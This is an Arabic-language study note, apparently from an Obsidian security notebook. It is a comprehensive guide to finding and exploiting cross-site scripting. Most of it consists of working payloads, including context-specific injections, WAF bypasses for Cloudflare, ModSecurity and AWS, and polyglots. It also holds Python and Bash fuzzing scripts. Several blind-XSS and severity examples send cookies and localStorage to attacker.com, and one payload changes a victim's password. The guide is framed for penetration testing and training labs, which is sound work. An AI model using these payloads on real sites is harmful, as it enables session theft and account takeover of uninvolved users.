> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[08-client-side-vulnerabilities/README|💻 ثغرات جانب العميل]] / [[08-client-side-vulnerabilities/01-xss/README|📁 01-xss]]

---

# 🎯 **XSS (Cross-Site Scripting) - الدليل الشامل**

## 📌 **ما هو XSS؟**
هجوم يتم فيه حقن كود JavaScript خبيث في صفحات الويب التي يرها المستخدمون الآخرون.

---

## 🔍 **أنواع XSS الثلاثة الرئيسية**

### **1. Reflected XSS (XSS المنعكس)**
```javascript
// مثال: https://target.com/search?q=<script>alert(1)</script>
// الكود ينعكس من الطلب إلى الاستجابة مباشرة
```

### **2. Stored XSS (XSS المخزن)**
```javascript
// مثال: تعليق في مدونة يحتوي على كود خبيث
// يتم تخزينه في قاعدة البيانات وعرضه لكل الزوار
```

### **3. DOM-based XSS**
```javascript
// مثال: document.write(location.hash.substring(1))
// يتم تنفيذه في متصفح الضحية بدون تدخل الخادم
```

---

## 🎯 **كيفية اكتشاف XSS - خطوة بخطوة**

### **الخطوة 1: تحديد نقاط الدخول (Input Vectors)**

#### **أماكن البحث عن XSS:**
```http
# 1. معلمات URL
/search?q=§test§
/user?id=§123§
/page?name=§value§

# 2. رؤوس HTTP
User-Agent: §Mozilla§
Referer: §https://google.com§
X-Forwarded-For: §192.168.1.1§

# 3. بيانات POST
username=§admin§&password=§pass§
{"name": "§test§", "email": "§test@test.com§"}

# 4. ملفات الرفع
filename=§test.jpg§
filetype=§image§

# 5. DOM Sources
document.location
document.URL
document.referrer
window.name
localStorage
sessionStorage
```

### **الخطوة 2: اختبار الحقول الأساسية**

#### **Payloads أولية للاختبار:**
```javascript
// 1. Basic test payloads
"><script>alert(1)</script>
'><script>alert(1)</script>
"><img src=x onerror=alert(1)>
javascript:alert(1)
"onmouseover="alert(1)

// 2. Encoding test payloads
%3Cscript%3Ealert(1)%3C/script%3E
&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;
<scr<script>ipt>alert(1)</scr</script>ipt>

// 3. Context-aware payloads
// Inside HTML tag: "><script>alert(1)</script>
// Inside attribute: " onmouseover="alert(1)
// Inside JavaScript: ';alert(1);//
// Inside CSS: </style><script>alert(1)</script>
```

### **الخطوة 3: فهم السياق (Context)**

#### **كيفية تحديد السياق:**
```html
<!-- 1. Inside HTML tag -->
<div>§USER_INPUT§</div>
<!-- Payload: </div><script>alert(1)</script><div> -->

<!-- 2. Inside HTML attribute -->
<input value="§USER_INPUT§">
<!-- Payload: "><script>alert(1)</script> -->

<!-- 3. Inside JavaScript -->
<script>var name = '§USER_INPUT§';</script>
<!-- Payload: ';alert(1);// -->

<!-- 4. Inside URL/Path -->
<a href="§USER_INPUT§">Click</a>
<!-- Payload: javascript:alert(1) -->

<!-- 5. Inside CSS -->
<style>body { color: §USER_INPUT§ }</style>
<!-- Payload: red;}</style><script>alert(1)</script><style> -->
```

---

## 📋 **XSS Checklist الكامل**

### **✅ المرحلة 1: الاكتشاف والتعرف (Discovery)**

#### **1.1 مسح جميع نقاط الدخول**
```bash
# 1. استخراج جميع المعلمات
cat urls.txt | grep -oE "(\?|&)[^=]+=" | sort -u

# 2. فحص جميع النماذج (Forms)
# 3. البحث في JavaScript عن مصادر البيانات
# 4. فحص WebSocket messages
# 5. تحليل Web Storage (localStorage, sessionStorage)
```

#### **1.2 فحص خاصية الترميز (Encoding)**
```http
# Test different encodings
Original: <script>alert(1)</script>
URL encoded: %3Cscript%3Ealert%281%29%3C%2Fscript%3E
HTML encoded: &lt;script&gt;alert(1)&lt;/script&gt;
Unicode: \u003Cscript\u003Ealert(1)\u003C/script\u003E
```

### **✅ المرحلة 2: الاختبار الأولي (Initial Testing)**

#### **2.1 اختبار Payloads أساسية**
```javascript
// 1. Simple payloads
<script>alert(1)</script>
"><script>alert(1)</script>
'><script>alert(1)</script>
"><img src=x onerror=alert(1)>

// 2. Event handlers
" onfocus="alert(1)
' onmouseover='alert(1)
" autofocus onfocus="alert(1)

// 3. JavaScript pseudo-protocol
javascript:alert(1)
JaVaScRiPt:alert(1)
```

#### **2.2 اختبار التصفية (Filter Testing)**
```javascript
// Test for filter bypass
<scr<script>ipt>alert(1)</scr</script>ipt>
<svg onload=alert(1)>
<iframe src="javascript:alert(1)">
<body onload=alert(1)>
<details open ontoggle=alert(1)>
```

### **✅ المرحلة 3: اختبار السياق (Context Testing)**

#### **3.1 داخل علامات HTML**
```html
<!-- Test cases for HTML context -->
<!-- Case 1: Between tags -->
<div>§INPUT§</div>
Payload: </div><script>alert(1)</script><div>

<!-- Case 2: Inside attribute (unquoted) -->
<input value=§INPUT§>
Payload: ><script>alert(1)</script>

<!-- Case 3: Inside attribute (single quotes) -->
<input value='§INPUT§'>
Payload: '><script>alert(1)</script>

<!-- Case 4: Inside attribute (double quotes) -->
<input value="§INPUT§">
Payload: "><script>alert(1)</script>
```

#### **3.2 داخل كود JavaScript**
```javascript
// Test cases for JavaScript context
// Case 1: Inside quotes
var name = '§INPUT§';
Payload: ';alert(1);//

// Case 2: Inside function
document.write('§INPUT§');
Payload: ');alert(1);//

// Case 3: Inside eval()
eval('§INPUT§');
Payload: alert(1)
\"-alert(1)}//

// Case 4: Inside setTimeout
setTimeout('§INPUT§', 1000);
Payload: alert(1)
```

#### **3.3 داخل CSS**
```css
/* Test cases for CSS context */
/* Case 1: Inside style attribute */
<div style="color: §INPUT§"></div>
Payload: red;}</style><script>alert(1)</script><style>

/* Case 2: Inside CSS file */
body { color: §INPUT§ }
Payload: red;}</style><script>alert(1)</script><style>
```

### **✅ المرحلة 4: اختبار Bypass للتصفية (Filter Bypass)**

#### **4.1 Bypass WAF/Filter الشائعة**
```javascript
// 1. Case variation
<ScRiPt>alert(1)</ScRiPt>
<sCrIpT>alert(1)</sCrIpT>

// 2. Encoding bypass
%3Cscript%3Ealert(1)%3C/script%3E
&#x3C;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3E;alert(1)

// 3. Double encoding
%253Cscript%253Ealert(1)%253C/script%253E

// 4. Null bytes
<script>alert(1)</script>
%00<script>alert(1)</script>

// 5. Line breaks
<script>
alert(1)
</script>
```

#### **4.2 Bypass باستخدام Tags بديلة**
```javascript
// Alternative tags for XSS
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<iframe src="javascript:alert(1)">
<video onloadstart=alert(1)>
<audio onplay=alert(1)>
<marquee onstart=alert(1)>
<details open ontoggle=alert(1)>
```

### **✅ المرحلة 5: الاختبار المتقدم (Advanced Testing)**

#### **5.1 DOM-based XSS Testing**
```javascript
// Sources to test
document.location
document.URL
document.documentURI
document.baseURI
location
location.href
location.search
location.hash
location.pathname
document.referrer
window.name
localStorage
sessionStorage

// Sinks to test
document.write()
document.writeln()
document.domain
element.innerHTML
element.outerHTML
element.insertAdjacentHTML()
element.setAttribute()
eval()
setTimeout()
setInterval()
Function()
```

#### **5.2 Blind XSS Testing**
```javascript
// 1. Basic blind payload
<script>fetch('https://attacker.com/?c='+document.cookie)</script>

// 2. With more details
<script>
var data = {
    url: location.href,
    cookies: document.cookie,
    localStorage: JSON.stringify(localStorage),
    userAgent: navigator.userAgent
};
fetch('https://attacker.com/log', {
    method: 'POST',
    body: JSON.stringify(data)
});
</script>

// 3. Using DNS callback
<script>
var img = new Image();
img.src = 'http://' + document.cookie + '.attacker.com';
</script>
```

#### **5.3 Mutation-based XSS Testing**
```javascript
// Test cases that mutate
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
<><img src=1 onerror=alert(1)>
<svg><style><textarea><script>alert(1)</script></textarea></style></svg>

<select><style><script>alert(1)</script></style></select>
```

---

## 🔧 **أدوات اكتشاف XSS**

### **Burp Suite للكشف عن XSS**

#### **1. استخدام Burp Scanner**
```bash
# إعدادات Scanner المتقدمة
1. Engagement → Scan Configurations
2. Create new configuration
3. XSS-specific settings:
   - Enable DOM XSS
   - Enable mutation testing
   - Set insertion points
```

#### **2. Manual Testing مع Repeater**
```http
# Request في Repeater
GET /search?q=§test§ HTTP/1.1
Host: target.com

# Send مع payloads مختلفة
```

#### **3. استخدام Intruder للـ Fuzzing**
```bash
# Intruder Configuration:
Attack Type: Sniper
Payloads: XSS payload wordlist
Grep Match: "alert", "onerror", "<script>"
```

### **أدوات مساعدة أخرى**
```bash
# 1. XSStrike
python3 xsstrike.py -u "https://target.com/search?q=test"

# 2. Dalfox
dalfox url "https://target.com/search?q=test"

# 3. XSS Hunter
# https://xsshunter.com/
```

---

## 🎯 **كيف أعرف إذا كانت XSS أم لا؟**

### **علامات وجود XSS محتملة**

#### **1. تحليل الاستجابة (Response Analysis)**
```javascript
// إذا رأيت في Response:
// 1. Inputك ظاهر بدون encoding
Your search: <script>alert(1)</script>

// 2. علامات HTML غير مرمزة
<div>USER_INPUT</div>  ← جيد
<div>&lt;script&gt;</div>  ← آمن
<div><script></div>  ← خطير!

// 3. Event handlers في الـ output
<div onmouseover="USER_INPUT">

// 4. Script tags في الـ output
<script>var x = 'USER_INPUT';</script>
```

#### **2. اختبار التأثير (Impact Testing)**
```javascript
// Payloads للإثبات:
// 1. Basic alert
<script>alert(document.domain)</script>

// 2. DOM-based
<img src=x onerror=alert(document.domain)>

// 3. إذا كان Alert يظهر → XSS مؤكد
// إذا لم يظهر → قد تحتاج لتجربة أخرى
```

#### **3. التحقق من الترميز (Encoding Verification)**
```bash
# اختبار إذا كان Input يتم ترميزه
Original: <script>test</script>
Output المتوقع: &lt;script&gt;test&lt;/script&gt;

# إذا كان Output مثل Input → XSS محتمل
# إذا كان Output مختلف → قد يكون آمن
```

### **طرق التحقق النهائية**

#### **1. Proof of Concept (PoC)**
```javascript
// إنشاء PoC يؤكد الثغرة
// مثال:
https://target.com/search?q=<script>alert('XSS_by_YOURNAME')</script>

// أو
https://target.com/page#'><img src=x onerror=alert('XSS_by_YOURNAME')>
```

#### **2. Blind XSS Verification**
```javascript
// استخدام خدمة خارجية
<script>
fetch('https://webhook.site/YOUR-TOKEN', {
    method: 'POST',
    body: 'XSS Confirmed at ' + location.href
});
</script>
```

#### **3. Context Verification**
```bash
# تحليل السياق بدقة
1. أين يظهر Inputك؟
2. كيف يتم معالجته؟
3. هل هناك filters؟
4. ما هي الـ sinks المستخدمة؟
```

---

## 📝 **Payload Selection Guide**

### **كيف أختار الـ Payload المناسب؟**

#### **1. حسب السياق (Based on Context)**

| السياق | Payload الموصى به |
|--------|------------------|
| **بين علامات HTML** | `</tag><script>alert(1)</script>` |
| **داخل attribute غير مقتبس** | `><script>alert(1)</script>` |
| **داخل attribute مفرد الاقتباس** | `'><script>alert(1)</script>` |
| **داخل attribute مزدوج الاقتباس** | `"><script>alert(1)</script>` |
| **داخل JavaScript مفرد الاقتباس** | `';alert(1);//` |
| **داخل JavaScript مزدوج الاقتباس** | `";alert(1);//` |
| **داخل JavaScript بدون اقتباس** | `alert(1)//` |
| **داخل URL/Path** | `javascript:alert(1)` |
| **داخل CSS** | `</style><script>alert(1)</script>` |

#### **2. حسب الـ Filter (Based on Filter)**

##### **إذا كان يحظر `<script>`:**
```javascript
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<iframe src="javascript:alert(1)">
```

##### **إذا كان يحظر `alert`:**
```javascript
<script>prompt(1)</script>
<script>confirm(1)</script>
<img src=x onerror=prompt(1)>
```

##### **إذا كان يحظر الأقواس `()`:**
```javascript
<script>alert`1`</script>
<img src=x onerror=alert`1`>
<svg onload=alert`1`>
```

##### **إذا كان يحظر المسافات:**
```javascript
<script>alert(1)</script>
<svg/onload=alert(1)>
<img/src=x/onerror=alert(1)>
```

#### **3. حسب المكان (Based on Location)**

##### **في Search Box:**
```javascript
"><script>alert(1)</script>
'><img src=x onerror=alert(1)>
```

##### **في Contact Form:**
```javascript
<script>fetch('https://attacker.com/?c='+document.cookie)</script>
```

##### **في URL Parameters:**
```javascript
https://target.com/page#<script>alert(1)</script>
https://target.com/page?return=javascript:alert(1)
```

##### **في File Upload:**
```html
<!-- إذا كان يسمح برفع HTML -->
<script>alert(1)</script>
```

### **Payload Testing Workflow**

```bash
# الخطوة 1: Basic payloads
<script>alert(1)</script>
"><script>alert(1)</script>
'><script>alert(1)</script>

# الخطوة 2: إذا لم تعمل، جرب event handlers
"><img src=x onerror=alert(1)>
' onmouseover='alert(1)
" autofocus onfocus="alert(1)

# الخطوة 3: إذا لم تعمل، جرب tags بديلة
<svg onload=alert(1)>
<iframe src="javascript:alert(1)">
<body onload=alert(1)>

# الخطوة 4: إذا لم تعمل، جرب encoding
%3Cscript%3Ealert(1)%3C/script%3E
&#x3C;script&#x3E;alert(1)

# الخطوة 5: إذا لم تعمل، جرب mutation
<scr<script>ipt>alert(1)</scr</script>ipt>
```

---

## 🛡️ **XSS Bypass Techniques المتقدمة**

### **1. WAF Bypass Techniques**

#### **Cloudflare Bypass:**
```javascript
// Bypass Cloudflare XSS filters
<svg/onload=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">
<math><mtext></mtext><maction actiontype="statusline#http://google.com" xlink:href="javascript:alert(1)">click
```

#### **ModSecurity Bypass:**
```javascript
// Bypass ModSecurity rules
<scr<script>ipt>alert(1)</scr</script>ipt>
<IMG SRC=`javascript:alert("RSnake says, 'XSS'")`>
<IMG SRC=javascript:alert(String.fromCharCode(88,83,83))>
```

#### **AWS WAF Bypass:**
```javascript
// Bypass AWS WAF
<svg><script>alert&#40;1&#41</script>
<details/open/ontoggle=alert(1)>
```

### **2. Advanced Context-Specific Bypass**

#### **في AngularJS:**
```javascript
{{constructor.constructor('alert(1)')()}}
{{$on.constructor('alert(1)')()}}
```

#### **في React.js:**
```javascript
javascript:{alert`1`}
data:text/html,<script>alert(1)</script>
```

#### **في Vue.js:**
```javascript
{{_c.constructor('alert(1)')()}}
```

### **3. Polyglot Payloads (تعمل في سياقات متعددة)**
```javascript
// Polyglot XSS payload
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */onerror=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e

// يعمل في:
// 1. HTML attribute
// 2. JavaScript string
// 3. URL
// 4. CSS
```

---

## 🔬 **XSS Detection and Verification Scripts**

### **Python Script للكشف عن XSS**
```python
#!/usr/bin/env python3
import requests
from urllib.parse import quote

class XSSDetector:
    def __init__(self, target_url):
        self.target_url = target_url
        self.session = requests.Session()
        self.results = []
    
    def test_payloads(self, param_name, param_value):
        """Test various XSS payloads"""
        
        payloads = [
            # Basic payloads
            '<script>alert(1)</script>',
            '"><script>alert(1)</script>',
            "'><script>alert(1)</script>",
            '"><img src=x onerror=alert(1)>',
            
            # Event handlers
            '" onmouseover="alert(1)',
            "' onfocus='alert(1)",
            ' autofocus onfocus="alert(1)"',
            
            # JavaScript pseudo-protocol
            'javascript:alert(1)',
            
            # Alternative tags
            '<svg onload=alert(1)>',
            '<body onload=alert(1)>',
            '<iframe src="javascript:alert(1)">',
            
            # Encoded payloads
            '%3Cscript%3Ealert%281%29%3C%2Fscript%3E',
            '&#x3C;script&#x3E;alert(1)',
            
            # Filter bypass
            '<scr<script>ipt>alert(1)</scr</script>ipt>',
            '<IMG SRC=`javascript:alert("XSS")`>',
        ]
        
        for payload in payloads:
            # Construct test URL
            test_value = param_value.replace('FUZZ', payload)
            
            try:
                response = self.session.get(
                    self.target_url.replace(param_name + '=FUZZ', 
                                          param_name + '=' + quote(test_value)),
                    timeout=5
                )
                
                # Check if payload appears in response
                if payload.replace('%3C', '<').replace('%3E', '>') in response.text:
                    print(f"[!] Potential XSS found: {payload}")
                    self.results.append({
                        'param': param_name,
                        'payload': payload,
                        'url': response.url
                    })
                    
            except Exception as e:
                continue
    
    def test_all_params(self, url_with_params):
        """Test all parameters in a URL"""
        from urllib.parse import urlparse, parse_qs
        
        parsed = urlparse(url_with_params)
        params = parse_qs(parsed.query)
        
        for param_name, param_values in params.items():
            for param_value in param_values:
                print(f"[*] Testing parameter: {param_name}")
                
                # Create test URL with FUZZ marker
                test_url = url_with_params.replace(
                    f"{param_name}={param_value}",
                    f"{param_name}=FUZZ"
                )
                
                self.target_url = test_url
                self.test_payloads(param_name, param_value)
    
    def save_results(self, filename):
        """Save results to file"""
        with open(filename, 'w') as f:
            for result in self.results:
                f.write(f"Parameter: {result['param']}\n")
                f.write(f"Payload: {result['payload']}\n")
                f.write(f"URL: {result['url']}\n")
                f.write("-" * 50 + "\n")

if __name__ == "__main__":
    # Example usage
    detector = XSSDetector("https://target.com/search?q=FUZZ")
    detector.test_payloads("q", "FUZZ")
    detector.save_results("xss_results.txt")
```

### **Bash Script للاختبار السريع**
```bash
#!/bin/bash
# quick_xss_test.sh

TARGET=$1
PARAM=$2

echo "[*] Testing XSS on: $TARGET"
echo "[*] Parameter: $PARAM"

# List of payloads to test
PAYLOADS=(
    "<script>alert(1)</script>"
    "\"><script>alert(1)</script>"
    "'><script>alert(1)</script>"
    "\"><img src=x onerror=alert(1)>"
    "\" onmouseover=\"alert(1)"
    "javascript:alert(1)"
    "<svg onload=alert(1)>"
)

for payload in "${PAYLOADS[@]}"; do
    echo "[*] Testing: $payload"
    
    # URL encode the payload
    encoded_payload=$(echo -n "$payload" | jq -sRr @uri)
    
    # Construct test URL
    test_url="${TARGET}?${PARAM}=${encoded_payload}"
    
    # Send request and check response
    response=$(curl -s "$test_url")
    
    # Check if payload appears (partially decoded)
    if echo "$response" | grep -q -E "(alert|script|onerror|onload)"; then
        echo "[!] Potential XSS found with payload: $payload"
        echo "    URL: $test_url"
        echo ""
    fi
done

echo "[+] Testing complete"
```

---

## 📊 **XSS Severity Assessment**

### **تقييم خطورة XSS**

| المعيار | خطورة منخفضة | خطورة متوسطة | خطورة عالية | خطورة حرجة |
|---------|-------------|-------------|------------|------------|
| **النوع** | Reflected | Stored | DOM-based | Universal |
| **التأثير** | UI فقط | سرقة Session | Account takeover | Full compromise |
| **المستخدمون المتأثرون** | المستخدم نفسه | مستخدمون محددون | جميع المستخدمين | الزوار والمستخدمين |
| **التحقق المطلوب** | تفاعل المستخدم | زيارة الصفحة | زيارة الصفحة | زيارة الموقع |
| **البيانات المعرضة** | لا شيء | Session data | Credentials | جميع البيانات |

### **Proof of Concept لكل مستوى**

#### **Low Severity:**
```javascript
<script>alert('XSS')</script>
// تأثير بسيط على الواجهة
```

#### **Medium Severity:**
```javascript
<script>alert(document.cookie)</script>
// سرقة بيانات الجلسة
```

#### **High Severity:**
```javascript
<script>
fetch('https://attacker.com/steal', {
    method: 'POST',
    body: document.cookie
});
</script>
// إرسال البيانات إلى خادم المهاجم
```

#### **Critical Severity:**
```javascript
<script>
// تغيير كلمة مرور المستخدم
fetch('/api/change-password', {
    method: 'POST',
    body: JSON.stringify({
        newPassword: 'hacked123'
    }),
    credentials: 'include'
});
</script>
// السيطرة الكاملة على الحساب
```

---

## 🚀 **Hands-on Labs وتمارين عملية**

### **تمارين للتدريب:**

#### **1. DVWA (Damn Vulnerable Web App)**
```bash
# Install DVWA
git clone https://github.com/digininja/DVWA
cd DVWA
# Follow setup instructions

# Test XSS on different levels:
# Low: No protection
# Medium: Basic filtering
# High: Advanced filtering
# Impossible: Proper protection
```

#### **2. PortSwigger XSS Labs**
```bash
# Access: https://portswigger.net/web-security/cross-site-scripting
# Complete all labs:
# - Reflected XSS
# - Stored XSS  
# - DOM-based XSS
# - Context-based XSS
```

#### **3. XSS Game by Google**
```bash
# Access: https://xss-game.appspot.com/
# Complete 6 levels of XSS challenges
```

### **تمارين مخصصة:**

#### **Exercise 1: Basic Reflected XSS**
```bash
# Target: http://testphp.vulnweb.com/search.php?test=query
# Goal: Execute alert(1)
# Hint: Try simple payload first
```

#### **Exercise 2: Filter Bypass**
```bash
# Target: Application with basic filter
# Filter removes: <script> and alert
# Goal: Execute JavaScript code
# Hint: Use alternative tags and functions
```

#### **Exercise 3: DOM-based XSS**
```bash
# Target: Page with JavaScript like:
# document.write(location.hash.substring(1))
# Goal: Execute code via URL fragment
# Hint: Use #payload in URL
```

---

## 📚 **Resources وموارد إضافية**

### **1. Payload Repositories**
```bash
# 1. PayloadsAllTheThings
https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection

# 2. OWASP XSS Filter Evasion Cheat Sheet
https://cheatsheetseries.owasp.org/cheatsheets/XSS_Filter_Evasion_Cheat_Sheet.html

# 3. PortSwigger XSS Cheat Sheet
https://portswigger.net/web-security/cross-site-scripting/cheat-sheet
```

### **2. Practice Platforms**
```bash
# 1. HackTheBox
# 2. TryHackMe
# 3. PentesterLab
# 4. Root-Me
```

### **3. Tools**
```bash
# 1. BeEF (Browser Exploitation Framework)
# 2. XSStrike
# 3. Dalfox
# 4. XSS Hunter
```

---

## 💡 **نصائح احترافية**

### **1. فهم السياق أولاً**
```bash
# لا ترسل payloads عشوائياً
1. تحليل HTML output
2. فهم كيفية معالجة المدخلات
3. تحديد السياق بدقة
4. اختبار payloads متعددة
```

### **2. التوثيق الجيد**
```bash
# سجل كل شيء
1. الصفحة المستهدفة
2. المعلمة المختبرة
3. Payloads المجربة
4. الاستجابات
5. النتائج
```

### **3. الإبداع في الاختبار**
```bash
# فكر خارج الصندوق
1. ادمج XSS مع ثغرات أخرى
2. اختبار سيناريوهات غير متوقعة
3. استغل منطق التطبيق
4. ابحث عن XSS في أماكن غير معتادة
```

### **4. التعلم المستمر**
```bash
# تابع التطورات
1. تابع تقنيات الـ bypass الجديدة
2. تعلم من حالات XSS حقيقية
3. شارك في مجتمع الأمن
4. ساعد الآخرين في التعلم
```

---

## 🎓 **الخلاصة**

**تذكر أن إتقان اكتشاف XSS يأتي مع:**
1. **الفهم العميق** لآلية عمل XSS
2. **الممارسة المستمرة** على تطبيقات حقيقية
3. **التحليل الدقيق** للاستجابات
4. **الإبداع** في اختبار الـ payloads
5. **التعلم** من كل اختبار

**ابدأ بالثغرات البسيطة، ثم تقدم للثغرات المعقدة. كل XSS تجده هو فرصة للتعلم!** 🔥

**هل تريد التركيز على نوع محدد من XSS أو تريد تمارين عملية معينة؟**